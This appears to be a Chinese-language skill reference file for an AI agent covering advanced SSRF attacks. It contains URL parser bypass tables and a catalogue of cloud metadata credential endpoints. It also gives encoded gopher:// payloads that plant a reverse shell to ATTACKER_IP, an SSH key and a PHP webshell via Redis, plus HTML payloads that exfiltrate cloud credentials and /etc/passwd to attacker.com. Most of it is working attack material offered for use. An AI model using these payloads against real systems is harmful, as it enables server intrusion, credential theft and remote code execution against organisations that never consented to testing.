# URL 解析器差异与高级 SSRF 技术

> **加载判据**：需 URL 解析器差异表、云元数据端点目录、gopher:// 载荷配方、DNS 重绑定剖析或无头浏览器/PDF 生成器 SSRF 模式时加载（主 [SKILL.md](./SKILL.md) 已在上下文）。

## 1. URL 解析器差异表
解析器对歧义 URL 的解释差异是 SSRF 过滤绕过核心。格式：`解析器 → 解析结果`。

### 1.1 权威部分解析
测试 URL：`http://evil.com@safe.com/path` —— 全部解析器均得主机 `safe.com`（`evil.com` 为 userinfo）：Python `urllib.parse.urlparse`、`requests`；Java `java.net.URL`、`java.net.URI`；PHP `parse_url`；Node.js `url.parse`(旧)、`new URL()`；Go `net/url.Parse`；cURL。
**利用**：过滤器与请求库解析结果不一致。

### 1.2 反斜杠处理
测试 URL：`http://evil.com\@safe.com/path`
```
Python urllib    → evil.com\@safe.com  (\ 非分隔符)
Python requests  → evil.com  (\ 当路径分隔符)
Java URL         → evil.com\@safe.com 或报错
PHP parse_url    → safe.com  (忽略权威部分反斜杠)
Node.js url.parse(旧) → evil.com  (\ 当 /)
Node.js new URL() → evil.com  (\ 规范化为 /)
Go net/url       → 报错或按字面 (严格解析)
cURL             → evil.com  (反斜杠当路径分隔符)
```

### 1.3 片段（`#`）处理
测试 URL：`http://evil.com#@safe.com/path` —— 全部得主机 `evil.com`：Python `urllib`/`requests`（`#` 开始片段）、Java `URL`（连接时剥离片段）、PHP `parse_url`（`#` 界定片段）、Node.js `url.parse`（片段被解析）、cURL（请求忽略片段）。
**利用**：过滤器视 `#@safe.com` 为片段（看到 `evil.com`），HTTP 客户端却发往另一结果。

### 1.4 空字节 / 编码分隔符
测试 URL：`http://safe.com%00@evil.com/` 与 `http://safe.com%23@evil.com/`
```
Python urllib   → %00 可能在 C 实现中于空字节截断 → safe.com
PHP parse_url   → %00 可能截断主机名 → safe.com
Node.js url.parse → 解码 %00 → 可能截断
Java URL / Go net/url → 通常拒绝空字节
cURL(旧)        → 空字节截断 → 连 safe.com 但路径指向 evil.com
```

### 1.5 IPv6 方括号混淆
测试 URL：`http://[::ffff:127.0.0.1]` 与 `http://[::ffff:169.254.169.254]`
```
Python urllib → 解析 IPv6 为映射 IPv4；PHP parse_url → 正确解析方括号
Node.js / Java / Go → 解析 IPv6 方括号；cURL → 连到映射后 IPv4
```
**利用**：拦 `127.0.0.1` 而未拦 `[::ffff:127.0.0.1]`。

### 1.6 端口处理差异
测试 URL：`http://safe.com:80@evil.com/` —— 均得 `evil.com`（`safe.com:80` 为 userinfo）：Python `urllib`、PHP `parse_url`、Node.js `url.parse`、Java `URL`。
**利用**：正则看字符串得 `safe.com`，解析器得 `evil.com`。

### 1.7 三斜杠 file 协议
测试 URL：`file:///etc/passwd` 与 `file://evil.com/etc/passwd`
```
cURL → file:///etc/passwd 读本地；file://evil.com/etc/passwd 在 Windows 走 SMB
Python urllib / Java → file:///etc/passwd 读本地；Node.js → 取决 fetch 库
```

## 2. 完整云元数据端点目录
各段代码块以 `P=<基准URL>` 定义公共前缀，后续每行 `P <后缀>` 表示一个完整 URL（拼接即可还原）。

### 2.1 AWS EC2
```
# IMDSv1（无需认证 — 最关键）P=http://169.254.169.254/latest/
P meta-data/
P meta-data/iam/security-credentials/{,ROLE_NAME}
P user-data
P meta-data/{hostname,local-ipv4,public-ipv4,public-keys/,network/interfaces/macs/}
P meta-data/identity-credentials/ec2/security-credentials/ec2-instance
P dynamic/instance-identity/document
# IMDSv2（若 SSRF 能发 PUT + 自定义头则可绕过）
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600
GET http://169.254.169.254/latest/meta-data/
X-aws-ec2-metadata-token: TOKEN_FROM_STEP1
# ECS 任务元数据
http://169.254.170.2/v2/credentials/<GUID>  # GUID 来自 AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
file:///proc/self/environ → AWS_ACCESS_KEY_ID、AWS_SECRET_ACCESS_KEY、AWS_SESSION_TOKEN
```

### 2.2 GCP
```
P=http://metadata.google.internal/computeMetadata/v1/   # 需要请求头：Metadata-Flavor: Google
P
P instance/{,hostname,zone,machine-type,network-interfaces/0/ip,service-accounts/}
P instance/service-accounts/default/{token,email,scopes}
P instance/attributes/{,kube-env}
P project/{project-id,attributes/ssh-keys}
http://169.254.169.254/computeMetadata/v1/  （备用 IP，带请求头）
# 绕过请求头：较早 GCP 版本不检查请求头；或 Metadata-Flavor: Google\r\nX-Ignore:
```

### 2.3 Azure
```
P=http://169.254.169.254/metadata/   # 需要请求头：Metadata: true
P instance{?api-version=2021-02-01,/compute?api-version=2021-02-01,/network?api-version=2021-02-01}
P identity/oauth2/token?api-version=2018-02-01&resource=https://{management.azure.com/,vault.azure.net,graph.microsoft.com/}
P instance/compute/userData?api-version=2021-01-01&format=text
http://169.254.130.1/  （Azure App Service，IP 与标准值不同！）
```

### 2.4 DigitalOcean
```
P=http://169.254.169.254/metadata/v1/   # 无需认证头
P {,id,hostname,region,interfaces/,dns/nameservers,user-data,vendor-data,floating_ip/ipv4/active}
```

### 2.5 阿里云（Aliyun）
```
P=http://100.100.100.200/latest/   # 无需认证头
P meta-data{/,/instance-id,/hostname,/image-id,/region-id,/ram/security-credentials/,/ram/security-credentials/ROLE_NAME,/private-ipv4,/eipv4}
P user-data
```

### 2.6 OCI
```
P=http://169.254.169.254/opc/v1/   # 需要请求头：Authorization: Bearer Oracle
P instance{/,/metadata/}
P identity/{cert.pem,key.pem,intermediate.pem}
http://169.254.169.254/opc/v2/instance/  （v2 需要认证头）
```

### 2.7 Kubernetes 服务账户
```
file:///var/run/secrets/kubernetes.io/serviceaccount/{token,ca.crt,namespace}
https://kubernetes.default.svc{/api,/api/v1/namespaces,/api/v1/namespaces/default/secrets,/api/v1/namespaces/default/pods,/api/v1/namespaces/kube-system/secrets}
http://NODE_IP:10255/{pods,spec}
http://NODE_IP:2379/v2/keys/{,registry/secrets/}
```

### 2.8 Hetzner / OpenStack
```
http://169.254.169.254/hetzner/v1/metadata{,/hostname,/instance-id,/private-networks}
http://169.254.169.254/openstack/latest/{meta_data.json,user_data,network_data.json}
```

## 3. GOPHER:// 载荷配方
`gopher://` 可发送原始 TCP 数据，与明文协议内部服务结合时威力强。

### 3.1 Gopher → Redis
crontab 反弹 shell：
```
gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2464%0D%0A%0A%0A*/1 * * * * bash -i >%26 /dev/tcp/ATTACKER_IP/4444 0>%261%0A%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron/%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```
解码后 RESP：`PING` / `SET 1 "\n\n*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\n\n\n"` / `CONFIG SET dir /var/spool/cron/` / `CONFIG SET dbfilename root` / `SAVE`
写 SSH authorized_keys：
```
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/root/.ssh/%0D%0ACONFIG%20SET%20dbfilename%20authorized_keys%0D%0ASET%20key%20%22%5Cn%5Cnssh-rsa%20AAAA...%20attacker%40host%5Cn%5Cn%22%0D%0ASAVE%0D%0A
```
写 PHP webshell：
```
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html/%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASET%20x%20%22%3C%3Fphp%20system%28%24_GET%5B%27c%27%5D%29%3B%3F%3E%22%0D%0ASAVE%0D%0A
```

### 3.2 Gopher → MySQL（无密码）
目标：`skip-grant-tables` 或 root 空密码。
```
gopher://127.0.0.1:3306/_%a3%00%00%01%85%a6%03%00%00%00%00%01%08%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00root%00%00mysql_native_password%00
```
```bash
python gopherus.py --exploit mysql   # 用户名 root，查询 SELECT * FROM mysql.user
python gopherus.py --exploit redis   # 输入 php（webshell）
```

### 3.3 Gopher → SMTP
```
gopher://127.0.0.1:25/_HELO%20attacker%0D%0AMAIL%20FROM%3A%3Cattacker%40evil.com%3E%0D%0ARCPT%20TO%3A%3Cadmin%40target.com%3E%0D%0ADATA%0D%0ASubject%3A%20SSRF%20Test%0D%0A%0D%0AYou%20are%20vulnerable%0D%0A.%0D%0AQUIT%0D%0A
```
解码：`HELO attacker` / `MAIL FROM:<attacker@evil.com>` / `RCPT TO:<admin@target.com>` / `DATA` / `Subject: SSRF Test` / `You are vulnerable` / `.` / `QUIT`

### 3.4 Gopher → FastCGI（PHP-FPM 9000）
```bash
python gopherus.py --exploit fastcgi  # 输入 /var/www/html/index.php，命令 id
```
载荷发送 `BEGIN_REQUEST`+`PARAMS`+`STDIN`，`PHP_VALUE=auto_prepend_file=php://input`，body 携带命令。

### 3.5 Gopher → Memcached
```
gopher://127.0.0.1:11211/_stats%0D%0A
gopher://127.0.0.1:11211/_get%20session:SESSIONID%0D%0A
gopher://127.0.0.1:11211/_set%20session:VICTIM%200%20900%2050%0D%0A{"user":"admin","role":"superadmin","id":1}%0D%0A
```

### 3.6 Gopher URL 编码规则
```
\r → %0D ; \n → %0A ; 空格 → %20
/ → %2F（路径部分；主机后第一个 / 是字面字符）
gopher://host:port/ 之后的 _ → 必需前缀（协议会丢弃）
```
若 SSRF 端点请求前做一次 URL 解码，需双重编码：`%0D%0A → %250D%250A`。

## 4. DNS 重绑定 — 详细攻击流程
过滤器流程：1)解析主机名→IP 2)检查内网 3)发请求。重绑定利用**第 2、3 步之间的时间差**。
```
1 攻击者控制 evil.com 的 DNS
2 受害应用收到 URL：http://evil.com/
3 应用解析 evil.com → 1.2.3.4（公网，通过过滤）
4 应用向 evil.com 发起 HTTP
5 DNS TTL 过期；新解析：evil.com → 127.0.0.1
6 HTTP 库再次解析 → 127.0.0.1
7 请求发往 127.0.0.1 → 访问内部资源
```
TTL 操纵：第 1 次响应 A 1.2.3.4 TTL=0；第 2 次响应 A 127.0.0.1 TTL=0；TTL=0 强制每次重新解析（某些解析器强制最小 TTL 30s/60s）。
工具：
```
# rbndr.us — 免费 DNS 重绑定服务，格式 FIRST_IP.SECOND_IP.rbndr.us
http://7f000001.01020304.rbndr.us/  # 127.0.0.1 与 1.2.3.4 交替
# ceye.io — DNS 重绑定 + 带外外带
# singularity — https://github.com/nccgroup/singularity
# 自定义权威 DNS：dnslib 提供 TTL=0 交替 A 记录
```
TOCTOU（应用**只解析一次**并直接用 IP 则重绑定失效）：
```
# 易受攻击（两次解析）：
ip = dns_resolve(hostname)     # 检查
if not is_internal(ip): allow
response = http_get(hostname)  # 使用（再次解析！）
# 不易受攻击（单次解析）：
ip = dns_resolve(hostname)
if not is_internal(ip): allow
response = http_get(ip)        # 直接用解析出的 IP
```
绕过 IMDSv2：IMDSv2 阻断带 X-Forwarded-For 的请求，但 DNS 重绑定请求来自实例自身：
```
1 SSRF 访问攻击者控制的 DNS 名称
2 第一次解析 → 公网 IP（通过过滤）
3 第二次解析 → 169.254.169.254
4 请求从实例自身网络到达 IMDS → 无 X-Forwarded-For → 成功
```

## 5. PDF / 截图生成器 SSRF

### 5.1 wkhtmltopdf
HTML→PDF，处理 `<iframe>`/`<img>`/`<link>`/`<script>`，每个触发一次服务端请求。
```html
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<link rel="stylesheet" href="http://169.254.169.254/latest/user-data">
<style>@import url('http://169.254.169.254/latest/meta-data/');</style>
<iframe src="http://attacker.com/redirect?url=http://169.254.169.254/latest/meta-data/"></iframe>
<script>
document.write('<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">');
</script>
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
<script>
x=new XMLHttpRequest;
x.onload=function(){document.write(this.responseText)};
x.open("GET","file:///etc/passwd");
x.send();
</script>
```

### 5.2 WeasyPrint
Python HTML/CSS→PDF，处理 `@import`、`url()`、`<link>`、`<img>`。
```html
<link rel="attachment" href="file:///etc/passwd">
<style>
@font-face { font-family: 'exfil'; src: url('http://169.254.169.254/latest/meta-data/'); }
</style>
<link rel="attachment" href="file:///etc/shadow">
```

### 5.3 Chrome Headless / Puppeteer
```html
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r => r.text())
  .then(t => { document.body.innerText = t; });
</script>
<script>
var ws = new WebSocket('ws://127.0.0.1:6379');
ws.onerror = function() { document.title = 'closed'; };
ws.onopen = function() { document.title = 'open'; };
</script>
<link rel="dns-prefetch" href="//data.attacker.com">
```

### 5.4 PhantomJS（已过时但仍会遇到）
```html
<script>
var page = require('webpage').create();
page.open('http://169.254.169.254/latest/meta-data/', function(status) {
  console.log(page.content);
  phantom.exit();
});
</script>
```

### 5.5 识别指纹
| 生成器 | User-Agent 特征 |
|---|---|
| wkhtmltopdf | `wkhtmltopdf`、`wkhtmltoimage` |
| Chrome Headless | `HeadlessChrome` |
| PhantomJS | `PhantomJS` |
| WeasyPrint | `WeasyPrint` |
| Puppeteer | `HeadlessChrome`（同 Chrome Headless） |

### 5.6 输出不可见时的外带
```html
<script>
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r => r.text())
  .then(t => { new Image().src = 'http://attacker.com/exfil?data=' + btoa(t); });
</script>
<script>
fetch('file:///etc/passwd')
  .then(r => r.text())
  .then(t => {
    var encoded = btoa(t).substring(0, 60);
    var img = new Image();
    img.src = 'http://' + encoded + '.attacker.com/';
  });
</script>
```

## 6. 其他绕过技术
```
# 6.1 开放重定向串联（过滤器允许 trusted.com 且其存在开放重定向 → 绕过）
http://trusted.com/redirect?url=http://169.254.169.254/latest/meta-data/
http://trusted.com/login?next=http://169.254.169.254/latest/meta-data/
# 6.2 URL 短链接（过滤器看到 bit.ly，客户端跟随重定向 → 内网 IP）
https://bit.ly/XXXXX → http://169.254.169.254/latest/meta-data/
# 6.3 带圈字母数字 / 全角字符（可规范化为 ASCII）
http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ → http://example.com
http://①②⑦.⓪.⓪.① → 可能解析为 127.0.0.1
http://１２７．０．０．１ （全角数字）
# 6.4 SSRF 中的 CRLF 注入（注入额外头或分割请求到达内部服务）
http://attacker.com/%0D%0AHost:%20169.254.169.254%0D%0A
# 6.5 HTTPS → HTTP 降级协议走私（过滤器只允许 HTTPS 而客户端跟随 HTTP 重定向）
https://attacker.com/redirect → 302 → http://169.254.169.254/
```
